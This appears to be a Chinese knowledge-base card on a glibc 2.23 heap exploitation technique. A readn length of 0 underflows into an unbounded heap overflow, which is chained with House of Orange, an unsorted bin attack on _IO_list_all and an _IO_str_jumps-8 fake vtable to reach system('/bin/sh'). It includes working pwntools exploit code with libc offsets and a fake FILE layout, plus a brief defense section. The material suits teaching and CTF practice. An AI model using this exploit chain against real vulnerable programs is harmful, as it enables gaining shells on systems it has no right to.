---
id: binary-pwn-heap-readn-size0-unbounded-overflow-house-of-orange-io-str-jumps-system
title: readn 长度参数为 0 退化为无界写入造成堆溢出：改 chunk size 进 unsorted bin 泄 libc，House of Orange 的 unsortedbin attack 劫持 _IO_list_all + _IO_str_jumps-8 vtable 调 system
type: scenario
domain: binary
path: binary/pwn/heap
technique: heap-readn-zero-size-overflow-house-of-orange-io-str-jumps
tags:
- heap
- glibc-2.23
- house-of-orange
- unsorted-bin-attack
- fsop
- io-list-all
- io-str-jumps
- readn
- pwn
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1300
  verified_at: '2026-12-15T11:12:04+08:00'
  notes: 已对照原文及12张图核对：readn (unsigned)(a2-1) 循环（08）、add_book scanner+0x50 限制（05）、checksec（04：Full RELRO、No canary、NX、No PIE）、exp 假 FILE fire 布局与触发步骤一致；已更正卡内保护写为 Full RELRO（04.png）、相邻 chunk 原 size 改为 0x51（0x40 请求）后再改 0xa1；原文未明写 glibc 版本，2.23 系按 libc 偏移推断，affected_versions 留空正确；dedup top 为 related（house-of-orange 各卡与 _IO_str_jumps 2.24-2.27 卡），入口 bug 模式与 vtable 变体不同，理由成立；无 sources、无 CTF/比赛名、domain=binary 与 path 第一段一致。
url: /docs/binary/pwn/heap/binary-pwn-heap-readn-size0-unbounded-overflow-house-of-orange-io-str-jumps-system/
draft: false
kb_aliases:
- readn size=0 堆溢出
- unsigned (a2-1) 无界读
- House of Orange _IO_list_all
- unsortedbin attack _IO_list_all
- _IO_str_jumps-8 vtable
- smallbin 0x61 fake FILE
- house of orange _free_buffer system
---

## 一句话结论

`readn(buf, size)` 用 `(unsigned)(size - 1) <= i` 作循环条件时，用户把长度填 `0` 会让 `size-1` 变成无符号极大值，循环退化为"读到换行为止"的无界写入，构成堆溢出；用它改大相邻 chunk 的 size 并 free 进 unsorted bin 泄 libc 后，走 House of Orange：unsorted bin attack 把 `main_arena+88` 写进 `_IO_list_all`，顺着 smallbin 0x61 链落到伪造 FILE（vtable 取 `_IO_str_jumps-8`，使 flush 时调用 `_IO_str_finish`，`_IO_buf_base` 放 `/bin/sh`、`_free_buffer` 放 `system`），malloc 报错/退出走 `_IO_flush_all_lockp` 时执行 `system("/bin/sh")`。

## 原理

- **溢出源（readn size=0）**：

  ```c
  unsigned __int64 readn(__int64 a1, int a2) {
      unsigned int v5 = 0;
      while (1) {
          result = (unsigned int)(a2 - 1);
          if ((unsigned int)result <= v5) break;   // a2=0 时 a2-1=0xFFFFFFFF，条件恒不成立
          read(0, &buf, 1);
          result = buf;
          if (buf == 10) break;                    // 只有读入 '\n' 才退出
          v3 = v5++;
          *(_BYTE *)(a1 + v3) = buf;
      }
      return result;
  }
  ```

  `add_book()` 用 `scanf("%u", &size)` 读 size（仅校验 `> 0x50` 报 "Too big!"），`malloc(size)` 后 `readn(buf, size)`：size=0 通过检查且 malloc(0) 仍返回一个小 chunk，随后 readn 的 `(unsigned)(0-1)=0xFFFFFFFF` 使循环一直写到换行符 → 写穿堆继续覆盖后续 chunk。
- **改 size 造 unsorted 泄 libc**：`add(author, 0, ...)` 溢出写 `'0'*0x18+p64(0xa1)` 等把下一个 chunk 的 size 改大（原 0x40 请求即 0x51 块 → 0xa1），再 `free` 该 chunk，按假 size 整块进 unsorted bin（覆盖邻块），`show` 读出 `fd/bk` → libc 基址（exp：`lbase=lleak-0x7ffff7dd1c31+0x7ffff7a0d000`，即 main_arena 偏移 0x3c4b31 附近的 2.23 布局）。
- **House of Orange 的三段**：
  1. **unsorted bin attack**：把 unsorted chunk 的 `bk` 改成 `_IO_list_all-0x10`（exp `iolistall=libc+0x3f2520`）；下一次 malloc 处理 unsorted bin 时执行 `bck->fd = unsorted_chunks(av)` → `*(_IO_list_all) = main_arena+88`；同时该假块 size 不合规会触发 `malloc_printerr`。
  2. **smallbin 链对齐**：伪造的 FILE 块 size 设为 `0x61`（落 smallbin[4]，`main_arena+88+0x68` 的 `_chain` 与 smallbin 链对齐，正好指到该假块）。
  3. **FSOP 调 system**：假 FILE 满足 `_IO_write_ptr(1) > _IO_write_base(0)`，flush 走 vtable 的 `_IO_OVERFLOW` 槽；vtable 设为 `_IO_str_jumps-8` 使该槽错位落到 `_IO_str_finish`，其调用 `_free_buffer(fp->_IO_buf_base)`；把 `_IO_buf_base` 设为 `/bin/sh` 地址、`_free_buffer`（fp+0xe8）设为 `system` → `system("/bin/sh")`。
- **假 FILE 布局（exp 的 fire）**：`p64(0) + p64(0x61)`（前半当作 smallbin 伪造 chunk 的 size）+ `p64(0)` + `p64(iolistall-0x10)`（bk）+ `p64(0)`（write_base）+ `p64(1)`（write_ptr）+ `p64(0)` + `p64(sh)`（buf_base）+ `p64(0)*19` + `p64(strjumps-8)`（0xd8 vtable）→ `ljust(0xe8)` 后 `p64(sys)`（0xe8 _free_buffer）。
- 程序保护：Full RELRO、No canary、NX enabled、No PIE（0x400000）。

## 触发条件

- 存在 `readn(buf, size)` 这类无符号长度比较、`size=0` 时可无界读的菜单堆题（glibc 2.23 无 vtable 校验时代；`_IO_str_jumps` `_free_buffer` 布局同 2.23）。
- 程序有 malloc(size) 后按 size 读入、且 size 可填 0（不拦 0）；有 free 功能可把改大 size 的 chunk 释放进 unsorted bin。
- 可溢出到相邻 chunk 头并控制其 size；能 `show` 已释放块泄 libc。
- 具备 `__malloc_hook` 之前的 FSOP 路径：`_IO_list_all`、`_IO_str_jumps` 地址按目标 libc 计算。

## 利用步骤

1. `add(author, 0, ...)` 触发 readn size=0 无界写：溢出改下一 chunk 的 size（如 0xa1）。
2. `free` 该 chunk 使大块进 unsorted bin；再 `add`/`show` 读 `fd/bk` 泄 libc 基址，算出 `_IO_list_all`、`_IO_str_jumps`、`system`、`/bin/sh`。
3. 释放一个 unsorted chunk 并把其内容改成 fake FILE（`bk=_IO_list_all-0x10`、size 0x61、`write_ptr>write_base`、`buf_base=/bin/sh`、vtable=`_IO_str_jumps-8`、`_free_buffer=system`）。
4. 触发一次 `malloc`（如再 `add` size=0x40）：unsorted bin attack 把 `main_arena+88` 写进 `_IO_list_all` 并走 `malloc_printerr`。
5. `_IO_flush_all_lockp` 沿链到 fake FILE → `_IO_str_finish` → `_free_buffer("/bin/sh")` → `system("/bin/sh")`。

## PoC

原文 exp 核心（假 FILE 构造段）：

```python
# libc 偏移（该 libc 实际值）
lbase      = lleak - 0x7ffff7dd1c31 + 0x7ffff7a0d000
sys        = lbase - 0x7ffff7a0d000 + 0x7ffff7a52390
sh         = lbase - 0x7ffff7a0d000 + 0x7ffff7b99d17
iolistall  = lbase - 0x7ffff7a0d000 + 0x7ffff7dd2520
strjumps   = lbase - 0x7ffff7a0d000 + 0x7ffff7dd07a0

fire = p64(0) + p64(0x61) + p64(0) + p64(iolistall-0x10) + p64(0) + p64(1) \
     + p64(0) + p64(sh) + p64(0)*19 + p64(strjumps-8)
fire = fire.ljust(0xe8, b'\x00') + p64(sys)
add('e', 0, b'\x00'*0x10 + fire)          # size=0 溢出写入 fake FILE

# 触发 malloc -> unsortedbin attack -> _IO_flush_all_lockp -> _IO_str_finish -> system('/bin/sh')
r.recvuntil('Your choice:'); r.sendline('1')
r.recvuntil('What is the author name?'); r.sendline('test')
r.recvuntil('How long is the book name?'); r.sendline(str(0x40))
r.interactive()
```

溢出改 size 段（原文 exp）：

```python
add('a'*0x10, 0, '0'*0x10)                    # 0 号：size=0 无界写
add('b'*0x10, 0x40, '1'*0x10)                 # 1 号
add('c'*0x10, 0x40, '2'*0x10)                 # 2 号
add('d'*0x10, 0x40, '3'*0x10)                 # 3 号
delete(0)
add('a'*0x10, 0, '0'*0x18 + p64(0xa1))        # 溢出把 1 号 size 改 0xa1
delete(1)                                     # 0xa0 进 unsorted bin 泄 libc
show(1)
```

## 变体与关联

- 同 FSOP 原语（vtable=_IO_str_jumps-8 → _IO_str_finish → _free_buffer）：[[binary-pwn-heap-io-str-jumps-finish-free-buffer-system]]（glibc 2.24–2.27 的 vtable 校验绕过；本卡是 2.23 无校验语境下的 House of Orange 组合）。
- House of Orange 两种入口：[[binary-pwn-heap-house-of-orange-unsortedbin-io-list-all-fsop-system]]（有 free、unsortedbin attack 劫持 _IO_list_all 后伪造 FILE）、[[binary-pwn-heap-house-of-orange-topchunk-fsop-io-list-all-system]]（无 free 经 top chunk sysmalloc 造 unsorted）；本卡补充 readn(size=0) 无界写这种溢出源与具体 smallbin 0x61 + _IO_str_jumps-8 vtable 布局。
- 相关：[[binary-pwn-heap-house-of-orange-fastbin-got-onegadget]]、[[binary-pwn-heap-house-of-orange-single-free-fastbin-malloc-hook-onegadget]]。
- 边界：glibc 2.24+ 起 `_IO_vtable_check` 校验 vtable 必须在段内（`_IO_str_jumps-8` 仍在段内可继续用但布局随版本变）；2.29+ tcache/指针保护变化需重算。

## 检测与防御

- 程序侧：`readn` 一类循环用有符号比较且对 `size==0` 特判（size==0 直接返回或拒收）；`scanf` 读 size 后校验 `size>0 && size<=限值` 再 malloc；free 后置空。
- 检测线索：用户请求把长度字段填 0；某 chunk size 大于申请值、unsorted 块覆盖邻块；`malloc_printerr` 后进程通过 `_IO_flush_all_lockp` 执行异常 vtable 调用。
- 缓解：升级 glibc（2.24+ vtable 校验、2.29+ top size 校验、2.32+ safe-linking、2.34+ 去 hook）；开启完整 RELRO + PIE + canary。
